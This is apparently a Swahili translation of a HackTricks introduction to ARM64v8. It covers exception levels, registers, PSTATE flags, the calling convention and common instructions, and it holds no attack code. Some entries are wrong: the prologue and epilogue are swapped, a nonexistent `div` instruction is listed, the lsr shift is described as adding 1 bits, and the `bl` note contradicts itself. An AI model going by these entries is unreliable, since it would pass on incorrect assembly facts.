# <span class="translation-source-anchor" id="introduction-to-arm64v8"></span>Utangulizi wa ARM64v8

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="exception-levels---el-arm64v8"></span>**Viwango vya Vighairi - EL (ARM64v8)**

Katika usanifu wa Armv8, Viwango vya Vighairi (EL) hufafanua kiwango cha upendeleo na mazingira ya utekelezaji. Usanifu huu hufafanua viwango vinne, kuanzia EL0 hadi EL3, ingawa si lazima mfumo fulani utumie kila kiwango kwa namna iliyoelezwa katika mfano wa jumla. <sup>[[5]](#references)</sup>

1. **EL0 - Hali ya Mtumiaji**:
   - Hiki ndicho kiwango chenye upendeleo mdogo zaidi, na hutumika kutekeleza msimbo wa kawaida wa programu.
   - Programu zinazoendeshwa katika EL0 hutenganishwa zenyewe kwa zenyewe na na programu ya mfumo, jambo linaloongeza usalama na uthabiti.
2. **EL1 - Hali ya Kiini cha Mfumo wa Uendeshaji**:
   - Kiini cha mifumo mingi ya uendeshaji huendeshwa katika kiwango hiki.
   - EL1 ina upendeleo zaidi kuliko EL0 na inaweza kufikia rasilimali za mfumo, lakini ikiwa na vizuizi fulani ili kuhakikisha uadilifu wa mfumo. Unatoka EL0 kwenda EL1 kwa kutumia agizo la SVC.
3. **EL2 - Hali ya Hypervisor**:
   - Kiwango hiki hutumika kwa uviritualishaji. Hypervisor inayoendeshwa katika EL2 inaweza kusimamia mifumo mingi ya uendeshaji (kila mmoja katika EL1 yake) inayoendeshwa kwenye maunzi yale yale halisi.
   - EL2 hutoa vipengele vya kutenganisha na kudhibiti mazingira yaliyovirtualishwa.
   - Kwa hiyo, programu za mashine pepe kama Parallels zinaweza kutumia `hypervisor.framework` kuwasiliana na EL2 na kuendesha mashine pepe bila kuhitaji viendelezi vya kiini.
   - Ili kutoka EL1 kwenda EL2, agizo la `HVC` hutumika.
4. **EL3 - Hali ya Kifuatiliaji Salama**:
   - Hiki ndicho kiwango chenye upendeleo zaidi, na mara nyingi hutumika kwa kuwasha mfumo kwa usalama na mazingira ya utekelezaji yanayoaminika.
   - EL3 inaweza kusimamia na kudhibiti ufikiaji kati ya hali salama na zisizo salama (kama vile kuwasha mfumo kwa usalama, mfumo wa uendeshaji unaoaminika, n.k.).
   - Programu huomba mpito kwenda kwa kifuatiliaji salama kwa kutumia agizo la `SMC` (Simu ya Kifuatiliaji Salama) pale kiolesura hicho kinapotekelezwa.
   - Nyaraka za zamani za usalama za Apple mara nyingi zilijadili **Ulinzi wa Viraka vya Kiini (KPP)** pamoja na utekelezaji wa ulinzi katika kiwango cha kifuatiliaji chenye upendeleo. Huu ni muktadha muhimu wa kihistoria, lakini madai ya jumla kwamba Apple haitumii tena EL3 au kwamba kila jukwaa la Apple hutekeleza KPP katika EL3 hayatumiki kwa mifumo yote ya vizazi tofauti. Badala yake, nyaraka za sasa za Apple zinaeleza ulinzi kama vile Ulinzi wa Uadilifu wa Kiini, Ulinzi wa Uadilifu wa Kichakataji-Saidizi cha Mfumo, SPTM na TXM; hakikisha unathibitisha SoC na toleo la mfumo wa uendeshaji linalochanganuliwa. <sup>[[6]](#references)</sup>

Matumizi ya viwango hivi huruhusu njia iliyopangwa na salama ya kusimamia vipengele mbalimbali vya mfumo, kuanzia programu za watumiaji hadi programu ya mfumo yenye upendeleo mkubwa zaidi. Mbinu ya ARMv8 kuhusu viwango vya upendeleo husaidia kutenga kwa ufanisi vipengele mbalimbali vya mfumo, na hivyo kuimarisha usalama na uimara wa mfumo.

## <span class="translation-source-anchor" id="registers-arm64v8"></span>**Sajili (ARM64v8)**

ARM64 ina **rejesta 31 za matumizi ya jumla**, zilizopewa majina kuanzia `x0` hadi `x30`. Kila moja inaweza kuhifadhi thamani ya **biti 64** (baiti 8). Kwa oparesheni za biti 32, rejesta hizo hizo hutajwa kama `w0` hadi `w30`. <sup>[[5]](#references)</sup>

1. **`x0`** hadi **`x7`** - Hizi hutumiwa kwa kawaida kama rejesta za muda na kupitisha vigezo kwa taratibu ndogo.
   - **`x0`** pia huhifadhi data inayorejeshwa na chaguo za kukokotoa
2. **`x8`** - Katika kernel ya Linux, `x8` hutumika kama nambari ya simu ya mfumo kwa agizo la `svc`. **Katika macOS, x16 ndiyo hutumika!**
3. **`x9`** hadi **`x15`** - Rejesta nyingine za muda, ambazo mara nyingi hutumika kwa vigezo vya ndani.
4. **`x16`** na **`x17`** - **Rejesta za miito ndani ya taratibu**. Rejesta za muda za thamani za papo hapo. Pia hutumika kwa miito ya chaguo za kukokotoa isiyo ya moja kwa moja na stuba za PLT (Jedwali la Uunganishaji wa Taratibu).
   - **`x16`** hutumika kama **nambari ya simu ya mfumo** kwa agizo la **`svc`** katika **macOS**.
5. **`x18`** - **Rejesta ya jukwaa**. Inaweza kutumika kama rejesta ya matumizi ya jumla, lakini kwenye baadhi ya majukwaa rejesta hii huhifadhiwa kwa matumizi mahususi ya jukwaa: kielekezi cha kizuizi cha mazingira ya nyuzi cha sasa katika Windows, au kielekezi cha **muundo wa kazi unaotekelezwa sasa katika kernel ya Linux**.
6. **`x19`** hadi **`x28`** - Hizi ni rejesta zinazohifadhiwa na mpokeaji. Chaguo la kukokotoa lazima lihifadhi thamani za rejesta hizi kwa ajili ya mpigaji wake, kwa hiyo huwekwa kwenye steki na kurejeshwa kabla ya kurudi kwa mpigaji.
7. **`x29`** - **Kielekezi cha fremu** cha kufuatilia fremu ya steki. Fremu mpya ya steki inapoundwa kwa sababu chaguo la kukokotoa limeitwa, rejesta ya **`x29`** **huhifadhiwa kwenye steki** na anwani ya kielekezi cha fremu **mpya** (anwani ya **`sp`** ) **huhifadhiwa kwenye rejesta hii**.
   - Rejesta hii pia inaweza kutumika kama **rejesta ya matumizi ya jumla** , ingawa kwa kawaida hutumika kurejelea **vigezo vya ndani**.
8. **`x30`** au **`lr`**- **Rejesta ya kiungo** . Huhifadhi **anwani ya kurejea** agizo la `BL` (Tawi lenye Kiungo) au `BLR` (Tawi lenye Kiungo kwa Rejesta) linapo tekelezwa, kwa kuhifadhi thamani ya **`pc`** kwenye rejesta hii.
   - Inaweza pia kutumika kama rejesta nyingine yoyote.
   - Ikiwa chaguo la kukokotoa la sasa linakaribia kuita chaguo jipya la kukokotoa na hivyo kubatilisha `lr`, litaanzia kwa kuihifadhi kwenye steki; hii ndiyo epilogi (`stp x29, x30 , [sp, #-48]; mov x29, sp` -> Hifadhi `fp` na `lr`, tenga nafasi na upate `fp` mpya) kisha uirejeshe mwishoni; hii ndiyo prologi (`ldp x29, x30, [sp], #48; ret` -> Rejesha `fp` na `lr` na urudi).
9. **`sp`** - **Kielekezi cha steki**, kinachotumika kufuatilia sehemu ya juu ya steki.
   - Thamani ya **`sp`** inapaswa daima kudumishwa ikiwa imepangiliwa kwa angalau **neno-quad** **upangiliaji** au hitilafu ya upangiliaji inaweza kutokea.
10. **`pc`** - **Kihesabuji cha programu**, kinachoelekeza kwenye agizo linalofuata. Rejesta hii inaweza kusasishwa tu kupitia uzalishaji wa vighairi, urejeshaji kutoka kwa vighairi na matawi. Agizo pekee za kawaida zinazoweza kusoma rejesta hii ni maagizo ya tawi yenye kiungo (BL, BLR), yanayohifadhi anwani ya **`pc`** katika **`lr`** (Rejesta ya Kiungo).
11. **`xzr`** - **Rejista sifuri**. Pia huitwa **`wzr`** inapokuwa katika umbo la rejista ya **32**-bit. Inaweza kutumika kupata thamani ya sifuri kwa urahisi (operesheni ya kawaida) au kufanya ulinganisho kwa kutumia **`subs`** , kama vile **`subs XZR, Xn, #10`** , huku data inayotokana na operesheni hiyo isihifadhiwe popote (katika **`xzr`**).

Rejista za **`Wn`** ni toleo la **32-bit** la rejista za **`Xn`** .

> [!TIP]
> Rejista za X0 hadi X18 ni tete, yaani thamani zake zinaweza kubadilishwa na miito ya vitendaji na vikatizo. Hata hivyo, rejista za X19 hadi X28 si tete, yaani thamani zake lazima zihifadhiwe katika miito ya vitendaji ("zinazohifadhiwa na kitendaji kinachoitwa").

### <span class="translation-source-anchor" id="simd-and-floating-point-registers"></span>Rejista za SIMD na nambari za desimali zinazoelea

Aidha, kuna **rejista nyingine 32 zenye urefu wa biti 128** zinazoweza kutumika katika operesheni zilizoboreshwa za SIMD (data nyingi kwa agizo moja) na kufanya hesabu za nambari za desimali zinazoelea. Hizi huitwa rejista za Vn, ingawa zinaweza pia kufanya kazi katika upana wa biti **64**, **32**, **16** na **8**, ambapo huitwa **`Qn`**, **`Dn`**, **`Sn`**, **`Hn`** na **`Bn`**.

### <span class="translation-source-anchor" id="system-registers"></span>Rejista za mfumo

**Kuna mamia ya rejista za mfumo**, zinazoitwa pia rejista za madhumuni maalum (SPR), ambazo hutumika kwa **kufuatilia** na **kudhibiti** tabia ya **vichakataji** .\
Zinaweza kusomwa au kuwekwa tu kwa kutumia maagizo maalum yaliyotengwa kwa ajili hiyo, **`mrs`** na **`msr`**.

Rejista maalum za **`TPIDR_EL0`** na **`TPIDDR_EL0`** hupatikana mara nyingi wakati wa uchanganuzi wa kinyume. Kiambishi tamati `EL0` kinaonyesha **kiwango cha chini kabisa cha kipekee** ambacho rejista inaweza kufikiwa kutoka humo (katika hali hii, EL0 ni kiwango cha kawaida cha kipekee (upendeleo) ambacho programu za kawaida hutumia).\
Mara nyingi hutumika kuhifadhi **anwani ya msingi ya eneo la hifadhi la ndani ya nyuzi** . Kwa kawaida, programu zinazoendeshwa katika EL0 zinaweza kusoma na kuandika rejista ya kwanza, lakini ya pili inaweza kusomwa kutoka EL0 na kuandikiwa kutoka EL1 (kama vile kernel).

- `mrs x0, TPIDR_EL0 ; Read TPIDR_EL0 into x0`
- `msr TPIDR_EL0, X0 ; Write x0 into TPIDR_EL0`

### **PSTATE**

**PSTATE** ina sehemu za hali ya kichakataji. Kunapotokea kipekee, hali husika huhifadhiwa katika **`SPSR_ELx`**, ambapo `x` hutambulisha kiwango cha kipekee kinachoshughulikia kipekee hicho, ili hali iweze kurejeshwa wakati wa kurudi.\
Sehemu hizi ndizo zinazoweza kufikiwa:

<figure><img src="../../../images/image (1196).png" alt=""><figcaption></figcaption></figure>

- Bendera za hali **`N`**, **`Z`**, **`C`** na **`V`** :
  - **`N`** humaanisha kuwa operesheni ilitoa matokeo hasi
  - **`Z`** humaanisha kuwa operesheni ilitoa sifuri
  - **`C`** humaanisha kuwa operesheni ilitoa carry
  - **`V`** humaanisha kuwa operesheni ilisababisha kufurika kwa nambari zenye alama:
    - Jumla ya nambari mbili chanya hutoa matokeo hasi.
    - Jumla ya nambari mbili hasi hutoa matokeo chanya.
    - Katika kutoa, nambari hasi kubwa inapopunguzwa kutoka kwa nambari chanya ndogo (au kinyume chake), na matokeo hayawezi kuwakilishwa ndani ya masafa ya ukubwa wa biti uliotolewa.
    - Ni dhahiri kwamba kichakataji hakijui kama operesheni ina namba zenye alama au la, kwa hiyo hukagua C na V kwenye operesheni na kuonyesha kama kulikuwa na uhamisho (carry), iwe ni ya namba zenye alama au zisizo na alama.

> [!WARNING]
> Si maagizo yote husasisha bendera hizi. Baadhi yake, kama **`CMP`** au **`TST`** , hufanya hivyo, na mengine yenye kiambishi tamati s, kama **`ADDS`** , pia hufanya hivyo.

- Bendera ya sasa ya **upana wa rejista (`nRW`)**: Ikiwa thamani ya bendera ni 0, programu itaendeshwa katika hali ya utekelezaji ya AArch64 itakapoanzishwa tena.
- **Kiwango cha Isipokuwa** cha sasa (**`EL`**): Programu ya kawaida inayoendeshwa katika EL0 itakuwa na thamani ya 0
- Bendera ya **hatua moja kwa wakati** (**`SS`**): Hutumiwa na vitatuzi kutekeleza hatua moja kwa wakati kwa kuweka bendera ya SS kuwa 1 ndani ya **`SPSR_ELx`** kupitia isipokuwa. Programu itaendesha hatua moja na kutoa isipokuwa ya hatua moja.
- Bendera ya **hali ya isipokuwa batili** (**`IL`**): Hutumiwa kuashiria programu yenye upendeleo inapofanya uhamisho batili wa kiwango cha isipokuwa; bendera hii huwekwa kuwa 1 na kichakataji huanzisha isipokuwa ya hali batili.
- Bendera za **`DAIF`** : Bendera hizi huruhusu programu yenye upendeleo kuzuia kwa kuchagua baadhi ya isipokuwa za nje.
  - Ikiwa **`A`** ni 1, ina maana kuwa **hitilafu za kusitishwa zisizo sawia** zitaanzishwa. **`I`** husanidiwa ili kujibu **maombi ya ukatizaji** kutoka kwa maunzi ya nje (IRQs), na F inahusiana na **maombi ya ukatizaji wa haraka** (FIRs).
- Bendera za **uteuzi wa kielekezi cha rafu** (**`SPS`**): Programu zenye upendeleo zinazoendeshwa katika EL1 na viwango vya juu zaidi zinaweza kubadilisha kati ya kutumia rejista yao wenyewe ya kielekezi cha rafu na ile ya modeli ya mtumiaji (kwa mfano, kati ya `SP_EL1` na `EL0`). Ubadilishaji huu hufanywa kwa kuandika kwenye rejista maalum ya **`SPSel`** . Hili haliwezi kufanywa kutoka EL0.

## <span class="translation-source-anchor" id="calling-convention-arm64v8"></span>**Mkataba wa Wito (ARM64v8)**

Mkataba wa wito wa ARM64 unasema kuwa **vigezo nane vya kwanza** vya chaguo za kukokotoa hupitishwa kwenye rejista **`x0` hadi `x7`**. Vigezo **vya ziada** hupitishwa kwenye **rafu**. Thamani ya **kurudishwa** hupitishwa kupitia rejista **`x0`**, au kupitia **`x1`** pia **ikiwa ina urefu wa biti 128**. Rejista za **`x19`** hadi **`x30`** na **`sp`** lazima **zihifadhiwe** wakati wote wa miito ya chaguo za kukokotoa.

Unaposoma chaguo la kukokotoa katika lugha ya assembly, tafuta **utangulizi na hitimisho la chaguo la kukokotoa**. **Utangulizi** kwa kawaida huhusisha **kuhifadhi kielekezi cha fremu (`x29`)**, **kuweka** **kielekezi kipya cha fremu**, na **kutenga nafasi kwenye rafu**. **Hitimisho** kwa kawaida huhusisha **kurejesha kielekezi cha fremu kilichohifadhiwa** na **kurudi** kutoka kwenye chaguo la kukokotoa.

### <span class="translation-source-anchor" id="calling-convention-in-swift"></span>Mkataba wa Wito katika Swift

Swift ina **mkataba wake wa wito** unaopatikana katika [**https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64**](https://github.com/apple/swift/blob/main/docs/ABI/CallConvSummary.rst#arm64)

## <span class="translation-source-anchor" id="common-instructions-arm64v8"></span>**Maagizo ya Kawaida (ARM64v8)**

Kwa kawaida, maagizo ya ARM64 huwa na **muundo wa `opcode dst, src1, src2`**, ambapo **`opcode`** ni **operesheni** itakayotekelezwa (kama vile `add`, `sub`, `mov`, n.k.), **`dst`** ni rejista ya **lengwa** ambamo matokeo yatahifadhiwa, na **`src1`** na **`src2`** ni rejista za **chanzo** . Thamani za mara moja pia zinaweza kutumiwa badala ya rejista za chanzo.

- **`mov`**: **Hamisha** thamani kutoka **rejista** moja hadi nyingine.
  - Mfano: `mov x0, x1` — Hii huhamisha thamani kutoka `x1` hadi `x0`.
- **`ldr`**: **Pakia** thamani kutoka **kumbukumbu** hadi kwenye **rejista**.
  - Mfano: `ldr x0, [x1]` — Hii hupakia thamani kutoka eneo la kumbukumbu linaloonyeshwa na `x1` hadi kwenye `x0`.
  - **Hali ya uhamisho wa nafasi (offset)**: Nafasi ya uhamisho inayoathiri kielekezi cha chanzo huonyeshwa, kwa mfano:
    - `ldr x2, [x1, #8]`, hii itapakia kwenye x2 thamani kutoka x1 + 8
    - `ldr x2, [x0, x1, lsl #2]`, hii itapakia kwenye x2 kipengee kutoka safu ya x0, katika nafasi ya x1 (faharasa) \* 4
  - **Hali ya kuorodhesha kabla (pre-indexed)**: Hii itafanya hesabu kwenye chanzo, kupata matokeo na pia kuhifadhi chanzo kipya kwenye chanzo.
    - `ldr x2, [x1, #8]!`, hii itapakia `x1 + 8` kwenye `x2` na kuhifadhi matokeo ya `x1 + 8` kwenye x1
    - `str lr, [sp, #-4]!`, Hifadhi rejista ya kiungo kwenye sp na usasishe rejista ya sp
  - **Hali ya kuorodhesha baada (post-index)**: Hii inafanana na ya awali, lakini anwani ya kumbukumbu hufikiwa kwanza, kisha nafasi ya uhamisho huhesabiwa na kuhifadhiwa.
    - `ldr x0, [x1], #8`, pakia `x1` kwenye `x0` na usasishe x1 kwa kutumia `x1 + 8`
  - **Uelekezaji unaohusiana na PC**: Katika hali hii, anwani ya kupakia huhesabiwa kwa kulinganisha na rejista ya PC
    - `ldr x1, =_start`, Hii itapakia kwenye x1 anwani ya mwanzo wa alama ya `_start`, ikihusishwa na PC ya sasa.
- **`str`**: **Hifadhi** thamani kutoka kwenye **rejista** hadi kwenye **kumbukumbu**.
  - Mfano: `str x0, [x1]` — Hii huhifadhi thamani iliyo kwenye `x0` katika eneo la kumbukumbu linaloonyeshwa na `x1`.
- **`ldp`**: **Pakia Jozi ya Rejista**. Agizo hili **hupakia rejista mbili** kutoka maeneo ya **kumbukumbu yanayofuatana** . Anwani ya kumbukumbu kwa kawaida huundwa kwa kuongeza nafasi ya uhamisho kwenye thamani iliyo katika rejista nyingine.
  - Mfano: `ldp x0, x1, [x2]` — Hii hupakia `x0` na `x1` kutoka maeneo ya kumbukumbu kwenye `x2` na `x2 + 8`, mtawalia.
- **`stp`**: **Hifadhi Jozi ya Rejista**. Agizo hili **huhifadhi rejista mbili** katika maeneo ya **kumbukumbu yanayofuatana** . Anwani ya kumbukumbu kwa kawaida huundwa kwa kuongeza nafasi ya uhamisho kwenye thamani iliyo katika rejista nyingine.
  - Mfano: `stp x0, x1, [sp]` — Hii huhifadhi `x0` na `x1` katika maeneo ya kumbukumbu kwenye `sp` na `sp + 8`, mtawalia.
  - `stp x0, x1, [sp, #16]!` — Hii huhifadhi `x0` na `x1` katika maeneo ya kumbukumbu kwenye `sp+16` na `sp + 24`, mtawalia, na kusasisha `sp` kwa `sp+16`.
- **`add`**: **Jumlisha** thamani za rejista mbili na uhifadhi matokeo kwenye rejista.
  - Sintaksia: add(s) Xn1, Xn2, Xn3 | #imm, \[shift #N | RRX]
    - Xn1 -> Lengwa
    - Xn2 -> Operandi 1
    - Xn3 | #imm -> Operandi 2 (rejista au thamani ya papo hapo)
    - \[shift #N | RRX] -> Tekeleza shift au uite RRX
  - Mfano: `add x0, x1, x2` — Hii hujumlisha thamani zilizo kwenye `x1` na `x2` na kuhifadhi matokeo kwenye `x0`.
  - `add x5, x5, #1, lsl #12` — Hii ni sawa na 4096 (1 iliyosogezwa mara 12) -> 1 0000 0000 0000 0000
  - **`adds`** Hii hutekeleza `add` na kusasisha bendera
- **`sub`**: **Toa** thamani za rejista mbili na uhifadhi matokeo kwenye rejista.
  - Angalia **`add`** **sintaksia**.
  - Mfano: `sub x0, x1, x2` — Hii hutoa thamani iliyo kwenye `x2` kutoka kwa `x1` na kuhifadhi matokeo kwenye `x0`.
  - **`subs`** Hii ni kama sub lakini husasisha bendera
- **`mul`**: **Zidisha** thamani za **rejista mbili** na uhifadhi matokeo kwenye rejista.
  - Mfano: `mul x0, x1, x2` — Hii huzidisha thamani zilizo kwenye `x1` na `x2` na kuhifadhi matokeo kwenye `x0`.
- **`div`**: **Gawanya** thamani ya rejista moja kwa nyingine na uhifadhi matokeo kwenye rejista.
  - Mfano: `div x0, x1, x2` — Hii hugawanya thamani iliyo kwenye `x1` kwa `x2` na kuhifadhi matokeo kwenye `x0`.
- **`lsl`**, **`lsr`**, **`asr`**, **`ror`, `rrx`**:
  - **Shift ya kimantiki kushoto**: Ongeza sufuri mwishoni huku ukisogeza biti nyingine mbele (zidisha kwa 2 mara n)
  - **Shift ya kimantiki kulia**: Ongeza biti 1 mwanzoni huku ukisogeza biti nyingine nyuma (gawanya kwa 2 mara n katika nambari zisizo na alama)
  - **Shift ya kihesabu kulia**: Kama **`lsr`**, lakini badala ya kuongeza sufuri ikiwa biti yenye uzito mkubwa zaidi ni 1, **biti 1 huongezwa** (gawanya kwa 2 mara n katika nambari zenye alama)
  - **Zungusha kulia**: Kama **`lsr`** , lakini biti yoyote inayoondolewa upande wa kulia huongezwa upande wa kushoto
  - **Zungusha kulia kwa kutumia carry**: Kama **`ror`**, lakini hutumia bendera ya carry kama "biti yenye uzito mkubwa zaidi". Kwa hiyo bendera ya carry huhamishwa hadi biti ya 31, na biti iliyoondolewa huhamishwa kwenye bendera ya carry.
- **`bfm`**: **Bit Filed Move**, operesheni hizi **nakili biti `0...n`** kutoka kwenye thamani na kuziweka katika nafasi **`m..m+n`**. **`#s`** hubainisha nafasi ya **biti ya kushoto kabisa** na **`#r`** hubainisha **kiasi cha kuzungusha kulia**.
  - Uhamishaji wa sehemu ya biti: `BFM Xd, Xn, #r`
  - Uhamishaji wa sehemu ya biti yenye alama: `SBFM Xd, Xn, #r, #s`
  - Uhamishaji wa sehemu ya biti isiyo na alama: `UBFM Xd, Xn, #r, #s`
- **Kutoa na Kuingiza Sehemu ya Biti:** Nakili sehemu ya biti kutoka kwenye rejista na kuiweka kwenye rejista nyingine.
  - **`BFI X1, X2, #3, #4`** Ingiza biti 4 kutoka X2 kuanzia biti ya 3 ya X1
  - **`BFXIL X1, X2, #3, #4`** Toa biti nne kuanzia biti ya 3 ya X2 na uzinakili kwenye X1
  - **`SBFIZ X1, X2, #3, #4`** Panua alama ya biti 4 kutoka X2 na kuziingiza kwenye X1 kuanzia nafasi ya biti ya 3, huku ukiweka biti za kulia kuwa sifuri
  - **`SBFX X1, X2, #3, #4`** Toa biti 4 kuanzia biti ya 3 kutoka X2, panua alama yake, na uweke matokeo kwenye X1
  - **`UBFIZ X1, X2, #3, #4`** Panua biti 4 kutoka X2 kwa sifuri na kuziingiza kwenye X1 kuanzia nafasi ya biti ya 3, huku ukiweka biti za kulia kuwa sifuri
  - **`UBFX X1, X2, #3, #4`** Toa biti 4 kuanzia biti ya 3 kutoka X2 na uweke matokeo yaliyopanuliwa kwa sifuri kwenye X1.
- **Kupanua Alama Hadi X:** Hupanua alama (au huongeza sufuri pekee katika toleo lisilo na alama) ya thamani ili kuwezesha kufanya operesheni nayo:
  - **`SXTB X1, W2`** Hupanua alama ya baiti **kutoka W2 hadi X1** (`W2` ni nusu ya `X2`) ili kujaza biti 64
  - **`SXTH X1, W2`** Hupanua alama ya nambari ya biti 16 **kutoka W2 hadi X1** ili kujaza biti 64
  - **`SXTW X1, W2`** Hupanua alama ya baiti **kutoka W2 hadi X1** ili kujaza biti 64
  - **`UXTB X1, W2`** Huongeza sufuri (isiyo na alama) kwenye baiti **kutoka W2 hadi X1** ili kujaza biti 64
- **`extr`:** Hutoa biti kutoka kwenye **jozi maalum ya rejista zilizounganishwa**.
  - Mfano: `EXTR W3, W2, W1, #3` Hii **huunganisha W1+W2** na kuchukua **kuanzia biti ya 3 ya W2 hadi biti ya 3 ya W1** kisha kuzihifadhi kwenye W3.
- **`cmp`**: **Linganisha** rejista mbili na uweke alama za masharti. Ni **jina mbadala la `subs`** linaloweka rejista lengwa kuwa rejista sifuri. Ni muhimu kujua kama `m == n`.
  - Inaunga mkono **sintaksia sawa na `subs`**
  - Mfano: `cmp x0, x1` — Hii hulinganisha thamani za `x0` na `x1` na kuweka alama za masharti ipasavyo.
- **`cmn`**: **Linganisha operandi hasi** . Katika hali hii ni **jina mbadala la `adds`** na hutumia sintaksia ileile. Ni muhimu kujua ikiwa `m == -n`.
- **`ccmp`**: Ulinganisho wa masharti; ni ulinganisho unaotekelezwa tu ikiwa ulinganisho uliotangulia ulikuwa kweli, na huweka biti za nzcv mahususi.
  - `cmp x1, x2; ccmp x3, x4, 0, NE; blt _func` -> ikiwa x1 != x2 na x3 < x4, ruka hadi func
    - Hii ni kwa sababu **`ccmp`** itatekelezwa tu ikiwa **`cmp` ya `NE` iliyotangulia**; ikiwa haikuwa hivyo, biti za `nzcv` zitawekwa kuwa 0 (jambo ambalo halitatimiza ulinganisho wa `blt`).
    - Hii pia inaweza kutumika kama `ccmn` (vilevile lakini hasi, kama `cmp` dhidi ya `cmn`).
- **`tst`**: Hukagua ikiwa thamani zozote zinazolinganishwa zote ni 1 (hufanya kazi kama ANDS bila kuhifadhi matokeo popote). Ni muhimu kukagua rejista kwa kutumia thamani na kuona ikiwa biti zozote za rejista zilizoonyeshwa na thamani hiyo ni 1.
  - Mfano: `tst X1, #7` Hukagua ikiwa biti zozote kati ya biti 3 za mwisho za X1 ni 1
- **`teq`**: Operesheni ya XOR inayotupa matokeo
- **`b`**: Tawi lisilo na masharti
  - Mfano: `b myFunction`
  - Kumbuka kuwa hii haitajaza rejista ya kiungo kwa anwani ya kurudi (haifai kwa miito ya utaratibu mdogo inayohitaji kurudi).
- **`bl`**: **Tawi** lenye kiungo, linalotumika **kuita** **utaratibu mdogo**. Huhifadhi **anwani ya kurudi katika `x30`**.
  - Mfano: `bl myFunction` — Hii huita chaguo la kukokotoa `myFunction` na kuhifadhi anwani ya kurudi katika `x30`.
  - Kumbuka kuwa hii haitajaza rejista ya kiungo kwa anwani ya kurudi (haifai kwa miito ya utaratibu mdogo inayohitaji kurudi).
- **`blr`**: **Tawi** lenye Kiungo kwenda kwenye Rejista, linalotumika **kuita** **utaratibu mdogo** ambao lengo lake **limebainishwa** katika **rejista**. Huhifadhi anwani ya kurudi katika `x30`. (Hii ni
  - Mfano: `blr x1` — Hii huita chaguo la kukokotoa ambalo anwani yake imo katika `x1` na kuhifadhi anwani ya kurudi katika `x30`.
- **`ret`**: **Rudi** kutoka kwenye **utaratibu mdogo**, kwa kawaida kwa kutumia anwani iliyo katika **`x30`**.
  - Mfano: `ret` — Hii hurudi kutoka kwenye utaratibu mdogo wa sasa kwa kutumia anwani ya kurudi iliyo katika `x30`.
- **`b.<cond>`**: Matawi ya masharti
  - **`b.eq`**: **Tawi ikiwa ni sawa**, kulingana na agizo la awali la `cmp`.
    - Mfano: `b.eq label` — Ikiwa agizo la awali la `cmp` liligundua thamani mbili zilizo sawa, huruka hadi `label`.
  - **`b.ne`**: **Tawi ikiwa si Sawa**. Agizo hili hukagua bendera za hali (zilizowekwa na agizo la awali la ulinganisho), na ikiwa thamani zilizolinganishwa hazikuwa sawa, huruka hadi lebo au anwani.
    - Mfano: Baada ya agizo la `cmp x0, x1`, `b.ne label` — Ikiwa thamani katika `x0` na `x1` hazikuwa sawa, huruka hadi `label`.
- **`cbz`**: **Linganisha na Kuruka Ikiwa Sifuri**. Agizo hili hulinganisha rejista na sifuri, na ikiwa zinafanana, huruka hadi lebo au anwani.
  - Mfano: `cbz x0, label` — Ikiwa thamani katika `x0` ni sifuri, huruka hadi `label`.
- **`cbnz`**: **Linganisha na Kuruka Ikiwa Si Sifuri**. Agizo hili hulinganisha rejista na sifuri, na ikiwa hazifanani, huruka hadi lebo au anwani.
  - Mfano: `cbnz x0, label` — Ikiwa thamani katika `x0` si sifuri, huruka hadi `label`.
- **`tbnz`**: Jaribu biti na uruke ikiwa si sifuri
  - Mfano: `tbnz x0, #8, label`
- **`tbz`**: Jaribu biti na uruke ikiwa ni sifuri
  - Mfano: `tbz x0, #8, label`
- **Operesheni za uteuzi wa masharti**: Hizi ni operesheni ambazo tabia yake hutegemea biti za masharti.
  - `csel Xd, Xn, Xm, cond` -> `csel X0, X1, X2, EQ` -> Ikiwa kweli, X0 = X1; ikiwa sivyo, X0 = X2
  - `csinc Xd, Xn, Xm, cond` -> Ikiwa kweli, Xd = Xn; ikiwa sivyo, Xd = Xm + 1
  - `cinc Xd, Xn, cond` -> Ikiwa kweli, Xd = Xn + 1; ikiwa sivyo, Xd = Xn
  - `csinv Xd, Xn, Xm, cond` -> Ikiwa kweli, Xd = Xn; ikiwa sivyo, Xd = NOT(Xm)
  - `cinv Xd, Xn, cond` -> Ikiwa kweli, Xd = NOT(Xn); ikiwa sivyo, Xd = Xn
  - `csneg Xd, Xn, Xm, cond` -> Ikiwa kweli, Xd = Xn; ikiwa sivyo, Xd = - Xm
  - `cneg Xd, Xn, cond` -> Ikiwa kweli, Xd = - Xn; ikiwa sivyo, Xd = Xn
  - `cset Xd, Xn, Xm, cond` -> Ikiwa kweli, Xd = 1; ikiwa sivyo, Xd = 0
  - `csetm Xd, Xn, Xm, cond` -> Ikiwa kweli, Xd = \<zote 1>, ikiwa sivyo, Xd = 0
- **`adrp`**: Kokotoa **anwani ya ukurasa ya alama** na uiweke kwenye rejista.
  - Mfano: `adrp x0, symbol` — Hii hukokotoa anwani ya ukurasa ya `symbol` na kuiweka kwenye `x0`.
- **`ldrsw`**: **Pakia** thamani yenye alama ya **biti 32** kutoka kwenye kumbukumbu na **upanue ishara yake hadi biti 64** . Hii hutumika katika visa vya kawaida vya SWITCH.
  - Mfano: `ldrsw x0, [x1]` — Hii hupakia thamani yenye alama ya biti 32 kutoka kwenye eneo la kumbukumbu linaloelekezwa na `x1`, huipanua ishara yake hadi biti 64, na kuiweka kwenye `x0`.
- **`stur`**: **Hifadhi thamani ya rejista kwenye eneo la kumbukumbu**, ukitumia uhamisho kutoka kwenye rejista nyingine.
  - Mfano: `stur x0, [x1, #4]` — Hii huhifadhi thamani katika `x0` kwenye anwani ya kumbukumbu iliyo juu kwa baiti 4 kuliko anwani iliyo sasa katika `x1`.
- **`svc`** : Fanya **mwito wa mfumo**. Inasimamia “Supervisor Call”. Kichakataji kinapotekeleza agizo hili, **hubadilika kutoka hali ya mtumiaji hadi hali ya kernel** na kuruka hadi eneo mahususi la kumbukumbu ambako msimbo wa **ushughulikiaji wa miito ya mfumo wa kernel** unapatikana.

  - Example:

    ```armasm
    mov x8, 93  ; Load the system call number for exit (93) into register x8.
    mov x0, 0   ; Load the exit status code (0) into register x0.
    svc 0       ; Make the system call.
    ```

### <span class="translation-source-anchor" id="function-prologue"></span>**Utangulizi wa Kazi**

1. **Hifadhi rejista ya kiungo na kiashiria cha fremu kwenye steki**:

```armasm
stp x29, x30, [sp, #-16]!  ; store pair x29 and x30 to the stack and decrement the stack pointer
```

